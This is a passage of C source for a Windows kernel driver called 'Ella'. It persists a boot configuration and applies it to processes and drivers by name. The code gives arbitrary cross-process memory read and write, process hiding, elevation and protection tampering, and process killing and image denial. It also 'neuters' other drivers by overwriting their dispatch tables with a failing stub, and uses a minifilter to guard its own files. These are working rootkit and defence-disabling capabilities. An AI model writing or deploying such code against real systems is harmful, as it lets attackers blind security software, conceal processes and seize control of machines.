    CHAR  Vendor[13];
} HYPERVISOR_INFO, * PHYPERVISOR_INFO;

/* ================================================================== */
/* Boot config persistence                                             */
/* ================================================================== */
static NTSTATUS SaveBootConfigToRegistryKernel(PBOOT_CONFIG C) {
    UNICODE_STRING kp; RtlInitUnicodeString(&kp, L"\\Registry\\Machine\\SYSTEM\\CurrentControlSet\\Services\\Ella\\Parameters");
    OBJECT_ATTRIBUTES oa = { sizeof(oa) };
    InitializeObjectAttributes(&oa, &kp, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
    HANDLE h = NULL;
    NTSTATUS st = ZwCreateKey(&h, KEY_SET_VALUE, &oa, 0, NULL, REG_OPTION_NON_VOLATILE, NULL);
    if (!NT_SUCCESS(st)) return st;
    UNICODE_STRING vn; RtlInitUnicodeString(&vn, L"BootConfig");
    st = ZwSetValueKey(h, &vn, 0, REG_BINARY, C, sizeof(BOOT_CONFIG));
    ZwClose(h); return st;
}
static NTSTATUS LoadBootConfigFromRegistryKernel(PBOOT_CONFIG Out) {
    UNICODE_STRING kp;
    RtlInitUnicodeString(&kp, L"\\Registry\\Machine\\SYSTEM\\CurrentControlSet\\Services\\Ella\\Parameters");
    OBJECT_ATTRIBUTES oa = { sizeof(oa) };
    InitializeObjectAttributes(&oa, &kp, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
    HANDLE h = NULL;
    NTSTATUS st = ZwOpenKey(&h, KEY_READ, &oa);
    if (!NT_SUCCESS(st)) return st;

    UNICODE_STRING vn;
    RtlInitUnicodeString(&vn, L"BootConfig");

    /* First try with a stack buffer that fits the current BOOT_CONFIG. */
    UCHAR small[sizeof(BOOT_CONFIG) + 32];
    ULONG need = 0;
    st = ZwQueryValueKey(h, &vn, KeyValuePartialInformation, small, sizeof(small), &need);

    /* If the value fit, parse it from the stack buffer. */
    if (NT_SUCCESS(st)) {
        PKEY_VALUE_PARTIAL_INFORMATION pi = (PKEY_VALUE_PARTIAL_INFORMATION)small;
        if (pi->Type != REG_BINARY) {
            ZwClose(h);
            return STATUS_OBJECT_TYPE_MISMATCH;
        }
        if (pi->DataLength == sizeof(BOOT_CONFIG)) {
            RtlCopyMemory(Out, pi->Data, sizeof(BOOT_CONFIG));
            if (Out->Count > MAX_BOOT_ENTRIES) Out->Count = 0;
            ZwClose(h);
            return STATUS_SUCCESS;
        }
        if (pi->DataLength > sizeof(BOOT_CONFIG)) {
            /* Newer driver wrote a larger struct; copy the prefix we understand. */
            RtlCopyMemory(Out, pi->Data, sizeof(BOOT_CONFIG));
            if (Out->Count > MAX_BOOT_ENTRIES) Out->Count = 0;
            ZwClose(h);
            return STATUS_SUCCESS;
        }
        /* Too small to be a valid BOOT_CONFIG. */
        ZwClose(h);
        return STATUS_NOT_FOUND;
    }

    /* Value didn't fit; need > sizeof(small). Allocate and retry once. */
    if (st != STATUS_BUFFER_OVERFLOW && st != STATUS_BUFFER_TOO_SMALL) {
        ZwClose(h);
        return st;
    }
    if (need < sizeof(KEY_VALUE_PARTIAL_INFORMATION)) {
        ZwClose(h);
        return STATUS_DATA_ERROR;
    }

    UCHAR* big = (UCHAR*)ExAllocatePoolWithTag(NonPagedPool, need, 'gCfB');
    if (!big) { ZwClose(h); return STATUS_INSUFFICIENT_RESOURCES; }

    ULONG got = 0;
    st = ZwQueryValueKey(h, &vn, KeyValuePartialInformation, big, need, &got);
    if (NT_SUCCESS(st)) {
        PKEY_VALUE_PARTIAL_INFORMATION pi = (PKEY_VALUE_PARTIAL_INFORMATION)big;
        if (pi->Type != REG_BINARY) {
            st = STATUS_OBJECT_TYPE_MISMATCH;
        }
        else if (pi->DataLength >= sizeof(BOOT_CONFIG)) {
            RtlCopyMemory(Out, pi->Data, sizeof(BOOT_CONFIG));
            if (Out->Count > MAX_BOOT_ENTRIES) Out->Count = 0;
            st = STATUS_SUCCESS;
        }
        else if (pi->DataLength >= sizeof(ULONG) * 2) {
            /* Partial struct: zero first, copy what we have. */
            RtlZeroMemory(Out, sizeof(BOOT_CONFIG));
            RtlCopyMemory(Out, pi->Data, pi->DataLength);
            if (Out->Count > MAX_BOOT_ENTRIES) Out->Count = 0;
            st = STATUS_SUCCESS;
        }
        else {
            st = STATUS_NOT_FOUND;
        }
    }
    ExFreePoolWithTag(big, 'gCfB');
    ZwClose(h);
    return st;
}
static NTSTATUS SaveBootConfigToDiskKernel(PBOOT_CONFIG C) {
    NTSTATUS st = STATUS_UNSUCCESSFUL;
    HANDLE h = NULL;

    BeginInternalFileOp();

    UNICODE_STRING p;
    RtlInitUnicodeString(&p, L"\\SystemRoot\\System32\\Ella.boot");
    OBJECT_ATTRIBUTES oa = { sizeof(oa) };
    InitializeObjectAttributes(&oa, &p, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
    IO_STATUS_BLOCK iosb = { 0 };
    st = ZwCreateFile(&h, FILE_WRITE_DATA | SYNCHRONIZE, &oa, &iosb,
        NULL, FILE_ATTRIBUTE_NORMAL, 0, FILE_OVERWRITE_IF,
        FILE_SYNCHRONOUS_IO_NONALERT, NULL, 0);
    if (!NT_SUCCESS(st)) goto done;

    st = ZwWriteFile(h, NULL, NULL, NULL, &iosb, C, sizeof(BOOT_CONFIG), NULL, NULL);

done:
    if (h) ZwClose(h);
    EndInternalFileOp();
    return st;
}
static NTSTATUS LoadBootConfigFromDiskKernel(PBOOT_CONFIG Out) {
    NTSTATUS st = STATUS_NOT_FOUND;
    HANDLE h = NULL;

    BeginInternalFileOp();

    UNICODE_STRING p;
    RtlInitUnicodeString(&p, L"\\SystemRoot\\System32\\Ella.boot");
    OBJECT_ATTRIBUTES oa = { sizeof(oa) };
    InitializeObjectAttributes(&oa, &p, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
    IO_STATUS_BLOCK iosb = { 0 };
    st = ZwCreateFile(&h, FILE_READ_DATA | SYNCHRONIZE, &oa, &iosb,
        NULL, FILE_ATTRIBUTE_NORMAL, FILE_SHARE_READ, FILE_OPEN,
        FILE_SYNCHRONOUS_IO_NONALERT, NULL, 0);
    if (!NT_SUCCESS(st)) goto done;

    st = ZwReadFile(h, NULL, NULL, NULL, &iosb, Out, sizeof(BOOT_CONFIG), NULL, NULL);
    if (NT_SUCCESS(st) && Out->Count > MAX_BOOT_ENTRIES) Out->Count = 0;

done:
    if (h) ZwClose(h);
    EndInternalFileOp();
    return st;
}

/* ================================================================== */
/* FindPidByImageName                                                  */
/* ================================================================== */
static BOOLEAN NameMatchesImage(PCWSTR Name, PCSTR imgAnsi) {
    if (!Name || !imgAnsi) return FALSE;
    WCHAR w[BOOT_NAME_LEN] = { 0 };
    ULONG i = 0;
    for (; imgAnsi[i] && i < BOOT_NAME_LEN - 1; i++) w[i] = (WCHAR)imgAnsi[i];
    w[i] = 0;
    if (WideStrEqualCI(w, Name)) return TRUE;
    if (i < BOOT_NAME_LEN - 5) {
        w[i++] = L'.'; w[i++] = L'e'; w[i++] = L'x'; w[i++] = L'e'; w[i] = 0;
        if (WideStrEqualCI(w, Name)) return TRUE;
    }
    return FALSE;
}
static BOOLEAN IsForbiddenDriver(PCWSTR Name) {
    static const WCHAR* f[] = {
        L"Ella", L"FltMgr", L"ntfs", L"ntoskrnl", L"Win32k", L"tcpip",
        L"NDIS", L"Wdf01000", L"CLASSPNP", L"volsnap", L"volmgr",
        L"disk", L"partmgr", L"storport", L"mountmgr", L"fvevol",
    };
    for (ULONG i = 0; i < ARRAYSIZE(f); i++)
        if (WideStrEqualCI(Name, f[i])) return TRUE;
    return FALSE;
}

static NTSTATUS EnumDriverServices(PDRV_ENTRY out, ULONG maxEntries, PULONG pCount) {
    *pCount = 0;
    UNICODE_STRING kp;
    RtlInitUnicodeString(&kp, L"\\Registry\\Machine\\System\\CurrentControlSet\\Services");
    OBJECT_ATTRIBUTES oa = { sizeof(oa) };
    InitializeObjectAttributes(&oa, &kp, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
    HANDLE hSvc = NULL;
    NTSTATUS st = ZwOpenKey(&hSvc, KEY_ENUMERATE_SUB_KEYS | KEY_READ, &oa);
    if (!NT_SUCCESS(st)) return st;
    ULONG idx = 0;
    for (;;) {
        UCHAR nameBuf[512];
        ULONG nameLen = 0;
        st = ZwEnumerateKey(hSvc, idx, KeyBasicInformation, nameBuf, sizeof(nameBuf), &nameLen);
        if (st == STATUS_NO_MORE_ENTRIES) { st = STATUS_SUCCESS; break; }
        if (!NT_SUCCESS(st)) break;
        PKEY_BASIC_INFORMATION kbi = (PKEY_BASIC_INFORMATION)nameBuf;
        if (kbi->NameLength == 0 || kbi->NameLength >= DRV_NAME_LEN * sizeof(WCHAR)) { idx++; continue; }
        UNICODE_STRING sub;
        sub.Buffer = kbi->Name;
        sub.Length = kbi->NameLength;
        sub.MaximumLength = kbi->NameLength;
        OBJECT_ATTRIBUTES soa = { sizeof(soa) };
        InitializeObjectAttributes(&soa, &sub, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, hSvc, NULL);
        HANDLE hSub = NULL;
        if (NT_SUCCESS(ZwOpenKey(&hSub, KEY_READ, &soa))) {
            ULONG type = 0, start = 0;
            UCHAR buf[1024]; ULONG need = 0;
            UNICODE_STRING vn;
            RtlInitUnicodeString(&vn, L"Type");
            if (NT_SUCCESS(ZwQueryValueKey(hSub, &vn, KeyValuePartialInformation, buf, sizeof(buf), &need)))
                type = *(ULONG*)((PKEY_VALUE_PARTIAL_INFORMATION)buf)->Data;
            RtlInitUnicodeString(&vn, L"Start");
            if (NT_SUCCESS(ZwQueryValueKey(hSub, &vn, KeyValuePartialInformation, buf, sizeof(buf), &need)))
                start = *(ULONG*)((PKEY_VALUE_PARTIAL_INFORMATION)buf)->Data;
            if ((type == SERVICE_KERNEL_DRIVER || type == SERVICE_FILE_SYSTEM_DRIVER) &&
                *pCount < maxEntries) {
                PDRV_ENTRY e = &out[*pCount];
                RtlZeroMemory(e, sizeof(*e));
                RtlCopyMemory(e->ServiceName, kbi->Name, kbi->NameLength);
                e->Type = type;
                e->Start = start;
                RtlInitUnicodeString(&vn, L"ImagePath");
                if (NT_SUCCESS(ZwQueryValueKey(hSub, &vn, KeyValuePartialInformation, buf, sizeof(buf), &need))) {
                    PKEY_VALUE_PARTIAL_INFORMATION pi = (PKEY_VALUE_PARTIAL_INFORMATION)buf;
                    if (pi->Type == REG_SZ && pi->DataLength >= 2) {
                        ULONG chars = pi->DataLength / sizeof(WCHAR);
                        if (chars >= DRV_PATH_LEN) chars = DRV_PATH_LEN - 1;
                        RtlCopyMemory(e->ImagePath, pi->Data, chars * sizeof(WCHAR));
                        e->ImagePath[chars] = 0;
                    }
                }
                (*pCount)++;
            }
            ZwClose(hSub);
        }
        idx++;
    }
    ZwClose(hSvc);
    return st;
}

static BOOLEAN IsImageLoadedByBase(PCWSTR BaseName) {
    if (!BaseName || !BaseName[0]) return FALSE;
    ULONG size = 0;
    ZwQuerySystemInformation(SystemModuleInformation, NULL, 0, &size);
    if (!size) return FALSE;
    PRTL_PROCESS_MODULES_X mods = ExAllocatePoolWithTag(NonPagedPool, size, 'dmLd');
    if (!mods) return FALSE;
    BOOLEAN found = FALSE;
    if (NT_SUCCESS(ZwQuerySystemInformation(SystemModuleInformation, mods, size, &size))) {
        for (ULONG i = 0; i < mods->NumberOfModules; i++) {
            const char* p = (const char*)mods->Modules[i].FullPathName +
                mods->Modules[i].OffsetToFileName;
            WCHAR w[256] = { 0 };
            ULONG j = 0;
            for (; p[j] && j < 255; j++) w[j] = (WCHAR)p[j];
            if (WideStrEqualCI(w, BaseName)) { found = TRUE; break; }
        }
    }
    ExFreePoolWithTag(mods, 'dmLd');
    return found;
}

static PCWSTR BaseNameOf(PCWSTR Path) {
    PCWSTR b = Path;
    for (PCWSTR q = Path; *q; q++) if (*q == L'\\' || *q == L'/') b = q + 1;
    return b;
}

static BOOLEAN NeuterMark(PCWSTR Name, PVOID DrvObj) {
    KIRQL i; BOOLEAN ok = FALSE;
    KeAcquireSpinLock(&g_NeuteredLock, &i);
    for (int k = 0; k < ELLA_MAX_NEUTERED; k++) {
        if (!g_Neutered[k].Active) {
            RtlStringCchCopyW(g_Neutered[k].Name, DRV_NAME_LEN, Name);
            g_Neutered[k].DrvObject = DrvObj;
            g_Neutered[k].Active = TRUE;
            ok = TRUE; break;
        }
    }
    KeReleaseSpinLock(&g_NeuteredLock, i);
    return ok;
}

static BOOLEAN NeuterIsMarked(PCWSTR Name) {
    KIRQL i; BOOLEAN r = FALSE;
    KeAcquireSpinLock(&g_NeuteredLock, &i);
    for (int k = 0; k < ELLA_MAX_NEUTERED; k++)
        if (g_Neutered[k].Active && WideStrEqualCI(g_Neutered[k].Name, Name)) { r = TRUE; break; }
    KeReleaseSpinLock(&g_NeuteredLock, i);
    return r;
}

static NTSTATUS StubDispatch(PDEVICE_OBJECT DevObj, PIRP Irp) {
    UNREFERENCED_PARAMETER(DevObj);
    Irp->IoStatus.Status = STATUS_INVALID_DEVICE_REQUEST;
    Irp->IoStatus.Information = 0;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return STATUS_INVALID_DEVICE_REQUEST;
}

static NTSTATUS NeuterDriverDispatch(PCWSTR Name, PDRIVER_OBJECT* pOut) {
    if (pOut) *pOut = NULL;
    if (!Name || !Name[0]) return STATUS_INVALID_PARAMETER;
    if (IsForbiddenDriver(Name)) return STATUS_ACCESS_DENIED;
    UNICODE_STRING kp, ip;
    WCHAR kbuf[512];
    RtlStringCchPrintfW(kbuf, 512,
        L"\\Registry\\Machine\\System\\CurrentControlSet\\Services\\%ws", Name);
    RtlInitUnicodeString(&kp, kbuf);
    OBJECT_ATTRIBUTES oa = { sizeof(oa) };
    InitializeObjectAttributes(&oa, &kp, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
    HANDLE h = NULL;
    if (!NT_SUCCESS(ZwOpenKey(&h, KEY_READ, &oa))) return STATUS_NOT_FOUND;
    WCHAR img[DRV_PATH_LEN] = { 0 };
    UCHAR buf[1024]; ULONG need = 0;
    UNICODE_STRING vn; RtlInitUnicodeString(&vn, L"ImagePath");
    NTSTATUS st = ZwQueryValueKey(h, &vn, KeyValuePartialInformation, buf, sizeof(buf), &need);
    ZwClose(h);
    if (!NT_SUCCESS(st)) return st;
    PKEY_VALUE_PARTIAL_INFORMATION pi = (PKEY_VALUE_PARTIAL_INFORMATION)buf;
    if (pi->Type != REG_SZ && pi->Type != REG_EXPAND_SZ) return STATUS_INVALID_PARAMETER;
    ULONG chars = pi->DataLength / sizeof(WCHAR);
    if (chars >= DRV_PATH_LEN) chars = DRV_PATH_LEN - 1;
    RtlCopyMemory(img, pi->Data, chars * sizeof(WCHAR));
    img[chars] = 0;
    WCHAR ntPath[DRV_PATH_LEN];
    if (img[0] == L'\\') {
        RtlStringCchCopyW(ntPath, DRV_PATH_LEN, img);
    }
    else {
        RtlStringCchPrintfW(ntPath, DRV_PATH_LEN, L"\\SystemRoot\\%ws", img);
    }
    RtlInitUnicodeString(&ip, ntPath);
    PFILE_OBJECT fo = NULL;
    PDEVICE_OBJECT devObj = NULL;
    st = IoGetDeviceObjectPointer(&ip, FILE_READ_ATTRIBUTES, &fo, &devObj);
    if (!NT_SUCCESS(st)) return st;
    PDRIVER_OBJECT drvObj = devObj->DriverObject;
    if (!drvObj) { ObDereferenceObject(fo); return STATUS_NOT_FOUND; }
    for (ULONG i = 0; i <= IRP_MJ_MAXIMUM_FUNCTION; i++)
        drvObj->MajorFunction[i] = StubDispatch;
    if (drvObj->FastIoDispatch)
        RtlZeroMemory(drvObj->FastIoDispatch, sizeof(FAST_IO_DISPATCH));
    NeuterMark(Name, drvObj);
    if (pOut) *pOut = drvObj;
    ObDereferenceObject(fo);
    return STATUS_SUCCESS;
}

static NTSTATUS DrvLoadByName(PCWSTR Name, PCWSTR Path, BOOLEAN CreateKey) {
    if (!Name || !Name[0]) return STATUS_INVALID_PARAMETER;
    if (IsForbiddenDriver(Name)) return STATUS_ACCESS_DENIED;
    WCHAR kbuf[512];
    RtlStringCchPrintfW(kbuf, 512,
        L"\\Registry\\Machine\\System\\CurrentControlSet\\Services\\%ws", Name);
    UNICODE_STRING kp; RtlInitUnicodeString(&kp, kbuf);
    if (CreateKey) {
        OBJECT_ATTRIBUTES oa = { sizeof(oa) };
        InitializeObjectAttributes(&oa, &kp, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
        HANDLE h = NULL; ULONG disp = 0;
        NTSTATUS cs = ZwCreateKey(&h, KEY_ALL_ACCESS, &oa, 0, NULL,
            REG_OPTION_NON_VOLATILE, &disp);
        if (!NT_SUCCESS(cs)) return cs;
        UNICODE_STRING vn; ULONG v;
        RtlInitUnicodeString(&vn, L"Type");  v = SERVICE_KERNEL_DRIVER;
        ZwSetValueKey(h, &vn, 0, REG_DWORD, &v, sizeof(v));
        RtlInitUnicodeString(&vn, L"Start"); v = SERVICE_DEMAND_START;
        ZwSetValueKey(h, &vn, 0, REG_DWORD, &v, sizeof(v));
        UNICODE_STRING vp, vv;
        RtlInitUnicodeString(&vp, L"ImagePath");
        RtlInitUnicodeString(&vv, Path);
        ZwSetValueKey(h, &vp, 0, REG_SZ, vv.Buffer, vv.Length + sizeof(WCHAR));
        ZwClose(h);
    }
    return ZwLoadDriver(&kp);
}

static NTSTATUS DrvUnloadByName(PCWSTR Name) {
    if (!Name || !Name[0]) return STATUS_INVALID_PARAMETER;
    if (IsForbiddenDriver(Name)) return STATUS_ACCESS_DENIED;
    WCHAR kbuf[512];
    RtlStringCchPrintfW(kbuf, 512,
        L"\\Registry\\Machine\\System\\CurrentControlSet\\Services\\%ws", Name);
    UNICODE_STRING kp; RtlInitUnicodeString(&kp, kbuf);
    return ZwUnloadDriver(&kp);
}

static BOOLEAN MemReqLooksSane(PMEM_REQ r, ULONG inLen, ULONG outLen, BOOLEAN IsWrite) {
    if (!r) return FALSE;
    if (!r->Pid || r->Pid == (HANDLE)4) return FALSE;
    if (r->Size == 0 || r->Size > ELLA_MEM_MAX) return FALSE;
    if (r->Address >= 0xFFFF000000000000ULL) return FALSE;
    if (r->Address + r->Size < r->Address) return FALSE;
    if (IsWrite) {
        if (inLen < sizeof(MEM_REQ) + r->Size) return FALSE;
    }
    else {
        if (inLen < sizeof(MEM_REQ)) return FALSE;
        if (outLen < sizeof(MEM_REQ) + r->Size) return FALSE;
    }
    return TRUE;
}

static NTSTATUS MemRead(HANDLE Pid, ULONG_PTR Address, PVOID OutBuf, ULONG Size, PULONG pOutLen) {
    PEPROCESS target = NULL;
    NTSTATUS st = PsLookupProcessByProcessId(Pid, &target);
    if (!NT_SUCCESS(st)) return st;
    SIZE_T copied = 0;
    st = MmCopyVirtualMemory(target, (PVOID)Address, PsGetCurrentProcess(), OutBuf, Size, KernelMode, &copied);
    ObDereferenceObject(target);
    if (pOutLen) *pOutLen = (ULONG)copied;
    if (copied > 0) return STATUS_SUCCESS;
    return st;
}
static NTSTATUS MemWrite(HANDLE Pid, ULONG_PTR Address, PVOID InBuf, ULONG Size, PULONG pOutLen) {
    PEPROCESS target = NULL;
    NTSTATUS st = PsLookupProcessByProcessId(Pid, &target);
    if (!NT_SUCCESS(st)) return st;
    SIZE_T copied = 0;
    st = MmCopyVirtualMemory(PsGetCurrentProcess(), InBuf, target, (PVOID)Address, Size, KernelMode, &copied);
    ObDereferenceObject(target);
    if (pOutLen) *pOutLen = (ULONG)copied;
    if (copied > 0) return STATUS_SUCCESS;
    return st;
}


static ULONG_PTR FindPidByImageName(PCWSTR Name, PBOOLEAN Found) {
    *Found = FALSE;
    ULONG size = 0x10000; PVOID buf = NULL;
    for (int t = 0; t < 8; t++) {
        buf = ExAllocatePoolWithTag(NonPagedPool, size, 'fPrP');
        if (!buf) return 0;
        ULONG needed = 0;
        NTSTATUS st = ZwQuerySystemInformation(SystemProcessInformation, buf, size, &needed);
        if (st == STATUS_INFO_LENGTH_MISMATCH) {
            ExFreePoolWithTag(buf, 'fPrP'); buf = NULL;
            size = needed + 0x1000; continue;
        }
        if (!NT_SUCCESS(st)) { ExFreePoolWithTag(buf, 'fPrP'); return 0; }
        break;
    }
    if (!buf) return 0;
    ULONG_PTR result = 0;
    PELLA_SPI_PREFIX spi = (PELLA_SPI_PREFIX)buf;
    for (;;) {
        HANDLE pid = spi->UniqueProcessId;
        if (pid && pid != (HANDLE)4) {
            PEPROCESS p = NULL;
            if (NT_SUCCESS(PsLookupProcessByProcessId(pid, &p))) {
                CHAR* img = PsGetProcessImageFileName(p);
                if (img && NameMatchesImage(Name, img)) { *Found = TRUE; result = (ULONG_PTR)pid; ObDereferenceObject(p); break; }
                ObDereferenceObject(p);
            }
        }
        if (!spi->NextEntryOffset) break;
        spi = (PELLA_SPI_PREFIX)((PUCHAR)spi + spi->NextEntryOffset);
    }
    ExFreePoolWithTag(buf, 'fPrP');
    return result;
}

/* ================================================================== */
/* Boot apply                                                          */
/* ================================================================== */
static NTSTATUS DenyImageByName(PCWSTR Name) {
    if (!Name || !Name[0]) return STATUS_INVALID_PARAMETER;
    KIRQL irql;
    KeAcquireSpinLock(&g_DeniedLock, &irql);
    for (ULONG i = 0; i < g_DeniedCount; i++) {
        if (g_DeniedPaths[i].Active && WideStrEqualCI(g_DeniedPaths[i].Suffix, Name)) {
            KeReleaseSpinLock(&g_DeniedLock, irql);
            return STATUS_SUCCESS;
        }
    }
    if (g_DeniedCount >= ELLA_MAX_DENIED) {
        KeReleaseSpinLock(&g_DeniedLock, irql);
        return STATUS_QUOTA_EXCEEDED;
    }
    RtlStringCchCopyW(g_DeniedPaths[g_DeniedCount].Suffix, DENY_NAME_LEN, Name);
    g_DeniedPaths[g_DeniedCount].Active = TRUE;
    g_DeniedCount++;
    KeReleaseSpinLock(&g_DeniedLock, irql);
    ELLA_LOG("[Ella] BootApply: denied '%ws'\n", Name);
    return STATUS_SUCCESS;
}

static NTSTATUS AllowImageByName(PCWSTR Name) {
    if (!Name || !Name[0]) return STATUS_INVALID_PARAMETER;
    KIRQL irql;
    KeAcquireSpinLock(&g_DeniedLock, &irql);
    for (ULONG i = 0; i < g_DeniedCount; i++) {
        if (g_DeniedPaths[i].Active && WideStrEqualCI(g_DeniedPaths[i].Suffix, Name)) {
            g_DeniedPaths[i].Active = FALSE;
            if (i == g_DeniedCount - 1) g_DeniedCount--;
            KeReleaseSpinLock(&g_DeniedLock, irql);
            ELLA_LOG("[Ella] BootApply: allowed '%ws'\n", Name);
            return STATUS_SUCCESS;
        }
    }
    KeReleaseSpinLock(&g_DeniedLock, irql);
    return STATUS_NOT_FOUND;
}
static BOOLEAN IsDeniedImagePath(PCUNICODE_STRING NtName) {
    BOOLEAN match = FALSE;
    KIRQL irql;
    KeAcquireSpinLock(&g_DeniedLock, &irql);
    for (ULONG i = 0; i < g_DeniedCount; i++) {
        if (!g_DeniedPaths[i].Active) continue;
        UNICODE_STRING s;
        RtlInitUnicodeString(&s, g_DeniedPaths[i].Suffix);
        if (NtName->Length < s.Length) continue;
        UNICODE_STRING t;
        t.Buffer = (PWCH)((PUCHAR)NtName->Buffer + NtName->Length - s.Length);
        t.Length = s.Length; t.MaximumLength = s.Length;
        if (RtlEqualUnicodeString(&t, &s, TRUE)) { match = TRUE; break; }
    }
    KeReleaseSpinLock(&g_DeniedLock, irql);
    return match;
}
static VOID ApplyBootActionsToPid(PBOOT_ENTRY e, HANDLE hp) {
    ELLA_LOG("[Ella] BootApply: pid=%p actions=0x%X\n", hp, e->Actions);
    if (e->Actions & BOOT_ACT_ELEVATE)    ElevateProcess(hp);
    if (e->Actions & BOOT_ACT_DELEVATE)   DeElevateProcess(hp);
    if (e->Actions & BOOT_ACT_PROTECT)    SetProtection(hp, e->ProtectValue);
    if (e->Actions & BOOT_ACT_UNPROTECT)  SetProtection(hp, 0);
    if (e->Actions & BOOT_ACT_HIDE)       HideProcessInternal(hp, TRUE);
    if (e->Actions & BOOT_ACT_UNHIDE)     HideProcessInternal(hp, FALSE);
    if (e->Actions & BOOT_ACT_SUSPEND)    SuspendProcessKernel(hp);
    if (e->Actions & BOOT_ACT_RESUME)     ResumeProcessKernel(hp);
    if (e->Actions & BOOT_ACT_KILL)       KillProcessKernel(hp);
    if (e->Actions & BOOT_ACT_DENY)       DenyImageByName(e->Name);
    if (e->Actions & BOOT_ACT_ALLOW)      AllowImageByName(e->Name);
}   /* <-- this closing brace must exist, and must be here */

static VOID ApplyBootActionsToDriver(PBOOT_ENTRY e) {
    ELLA_LOG("[Ella] BootApply(drv): '%ws' actions=0x%X\n", e->Name, e->Actions);
    if (e->Actions & BOOT_ACT_DRV_LOAD) {
        NTSTATUS st = DrvLoadByName(e->Name, e->DrvPath, TRUE);
        ELLA_LOG("[Ella] BootApply(drv): load '%ws' -> 0x%08X\n", e->Name, st);
    }
    if (e->Actions & BOOT_ACT_DRV_UNLOAD) {
        NTSTATUS st = DrvUnloadByName(e->Name);
        ELLA_LOG("[Ella] BootApply(drv): unload '%ws' -> 0x%08X\n", e->Name, st);
    }
    if (e->Actions & BOOT_ACT_DRV_NEUTER) {
        NTSTATUS st = NeuterDriverDispatch(e->Name, NULL);
        ELLA_LOG("[Ella] BootApply(drv): neuter '%ws' -> 0x%08X\n", e->Name, st);
    }
}

static VOID ResetBootAppliedFlags(VOID) {
    for (int i = 0; i < MAX_BOOT_ENTRIES; i++) {
        g_BootAppliedFlag[i] = FALSE;
        g_BootAppliedPid[i] = NULL;
        g_BootAppliedCt[i] = 0;
    }
}
static VOID ApplyBootConfigPass(VOID) {
    BOOT_CONFIG snap;
    KIRQL i;
    KeAcquireSpinLock(&g_BootConfigLock, &i);
    RtlCopyMemory(&snap, &g_BootConfig, sizeof(snap));
    KeReleaseSpinLock(&g_BootConfigLock, i);
    if (snap.Count == 0) return;
    for (ULONG k = 0; k < snap.Count; k++) {
        if (snap.Entries[k].Name[0] == 0) continue;
        if (snap.Entries[k].Actions &
            (BOOT_ACT_DRV_LOAD | BOOT_ACT_DRV_UNLOAD | BOOT_ACT_DRV_NEUTER)) {
            ApplyBootActionsToDriver(&snap.Entries[k]);
            continue;
        }
        BOOLEAN f = FALSE;
        ULONG_PTR pid = FindPidByImageName(snap.Entries[k].Name, &f);
        if (!f || pid == 0) {
            g_BootAppliedFlag[k] = FALSE; g_BootAppliedPid[k] = NULL; g_BootAppliedCt[k] = 0;
            continue;
        }
        LONGLONG ct = 0;
        PEPROCESS pe = NULL;
        if (NT_SUCCESS(PsLookupProcessByProcessId((HANDLE)pid, &pe))) {
            ct = PsGetProcessCreateTimeQuadPart(pe);
            ObDereferenceObject(pe);
        }
        if (g_BootAppliedFlag[k] && g_BootAppliedPid[k] == (HANDLE)pid && g_BootAppliedCt[k] == ct)
            continue;
        ELLA_LOG("[Ella] BootApply: entry %lu '%ws' matched pid %p\n", k, snap.Entries[k].Name, (void*)pid);
        ApplyBootActionsToPid(&snap.Entries[k], (HANDLE)pid);
        g_BootAppliedFlag[k] = TRUE;
        g_BootAppliedPid[k] = (HANDLE)pid;
        g_BootAppliedCt[k] = ct;
    }
}
/* ================================================================== */
/* Minifilter                                                          */
/* ================================================================== */

static const WCHAR* g_ProtectedPathSuffixes[] = {
    L"\\ProgramData\\Ella\\PopKernEL.exe",
    L"\\Windows\\System32\\drivers\\Ella.sys",
    L"\\Windows\\System32\\Ella.boot",
    L"\\Windows\\System32\\Ella.log",
};

static const WCHAR* g_ProtectedDirPrefixes[] = {
    L"\\ProgramData\\Ella\\",
};

static const WCHAR* g_ProtectedCapturePaths[] = {
    L"\\ProgramData\\Ella\\PopKernEL.exe",
    L"\\SystemRoot\\System32\\drivers\\Ella.sys",
    L"\\SystemRoot\\System32\\Ella.boot",
    L"\\ProgramData\\Ella",
};

#ifdef ELLA_WRITE_BITS
#undef ELLA_WRITE_BITS
#endif

#define ELLA_WRITE_BITS (DELETE                 | \
                         FILE_WRITE_DATA        | \
                         FILE_APPEND_DATA       | \
                         FILE_WRITE_ATTRIBUTES  | \
                         FILE_WRITE_EA          | \
                         WRITE_DAC              | \
                         WRITE_OWNER            | \
                         GENERIC_WRITE          | \
                         GENERIC_ALL)

/* TRUE if NtName contains Prefix aligned on a path-component boundary (case-insensitive). */
static BOOLEAN PathContainsDirectoryComponent(PCUNICODE_STRING NtName, PCWSTR Prefix) {
    if (!NtName || !NtName->Buffer || NtName->Length == 0 || !Prefix || Prefix[0] == L'\0') {
        return FALSE;
    }

    UNICODE_STRING p;
    RtlInitUnicodeString(&p, Prefix);
    if (NtName->Length < p.Length) {
        return FALSE;
    }

    ULONG maxOffset = NtName->Length - p.Length;
    for (ULONG offset = 0; offset <= maxOffset; offset += sizeof(WCHAR)) {
        ULONG charIndex = offset / sizeof(WCHAR);
        if (charIndex > 0 && NtName->Buffer[charIndex - 1] != L'\\') {
            continue;
        }

        UNICODE_STRING slice;
        slice.Buffer = (PWCH)((PUCHAR)NtName->Buffer + offset);
        slice.Length = p.Length;
        slice.MaximumLength = p.Length;

        if (RtlEqualUnicodeString(&slice, &p, TRUE)) {
            return TRUE;
        }
    }

    return FALSE;
}

static BOOLEAN IsProtectedPathName(PCUNICODE_STRING NtName) {
    if (!NtName || !NtName->Buffer || NtName->Length == 0) {
        return FALSE;
    }

    for (ULONG i = 0; i < ARRAYSIZE(g_ProtectedPathSuffixes); i++) {
        if (PathEndsWithComponent(NtName, g_ProtectedPathSuffixes[i])) {
            return TRUE;
        }
    }

    for (ULONG i = 0; i < ARRAYSIZE(g_ProtectedDirPrefixes); i++) {
